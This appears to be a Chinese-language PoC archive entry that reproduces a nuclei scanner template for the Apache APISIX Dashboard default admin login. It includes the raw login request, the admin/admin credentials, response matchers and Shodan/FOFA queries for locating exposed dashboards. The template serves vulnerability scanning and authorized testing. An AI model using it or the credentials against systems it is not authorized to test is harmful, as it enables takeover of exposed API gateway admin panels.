---
title: 'apisix-default-login: Apache Apisix Admin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Apisix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
biupoc_url: https://poc.biu.life/ti/YslNeJtxOwBJswJuh_QGU6t-dJnTj2MGaPoe5TkmMqGG37zV2wCqyr2Y59h3wSaDr2vw8a74LcVkcEEEa2UZST5PxpcBhpI
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/apisix_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
- https://s4e.io/tools/apache-apisix-admin-default-login-scanner
- https://www.tenable.com/plugins/was/114500
- https://apisix.apache.org/docs/apisix/admin-api/
- https://github.com/apache/apisix-dashboard/issues/478
- https://www.trendmicro.com/vinfo/us/security/news/cybercrime-and-digital-threats/apache-apisix-in-the-wild-exploitations-an-api-gateway-security-study
- https://apisix.apache.org/blog/2022/02/11/cve-2022-24112/
---

# apisix-default-login: Apache Apisix Admin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YslNeJtxOwBJswJuh_QGU6t-dJnTj2MGaPoe5TkmMqGG37zV2wCqyr2Y59h3wSaDr2vw8a74LcVkcEEEa2UZST5PxpcBhpI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Apisix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Apache Apisix default admin login was discovered.

## PoC

```yaml
id: apisix-default-login

info:
  name: Apache Apisix Admin - Default Login
  author: pdteam
  severity: high
  description: An Apache Apisix default admin login was discovered.
  reference:
    - https://apisix.apache.org/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    product: https://apisix.apache.org
    shodan-query: title:"Apache APISIX Dashboard"
    fofa-query: title="Apache APISIX Dashboard"
  tags: apisix,apache,default-login,vuln

http:
  - raw:
      - |
        POST /apisix/admin/user/login HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        Authorization:
        Content-Type: application/json;charset=UTF-8

        {"username":"{{user}}","password":"{{pass}}"}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"data":'
          - '"token":'
          - '{"code":0'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a004730450220340bd8278045fc1300997e09f4dae5f0cf2f77bd2ce365b817f87af42bfa025c022100bf555defe45aaac1050d3e39db0cfcfde6130427d8b9e55e3c175bd5319cf97a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apisix-default-login-apache-apisix-admin-default-login.yaml`](../../pocs/2025/2025_apisix-default-login-apache-apisix-admin-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/apisix_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
- https://s4e.io/tools/apache-apisix-admin-default-login-scanner
- https://www.tenable.com/plugins/was/114500
- https://apisix.apache.org/docs/apisix/admin-api/
- https://github.com/apache/apisix-dashboard/issues/478
- https://www.trendmicro.com/vinfo/us/security/news/cybercrime-and-digital-threats/apache-apisix-in-the-wild-exploitations-an-api-gateway-security-study
- https://apisix.apache.org/blog/2022/02/11/cve-2022-24112/
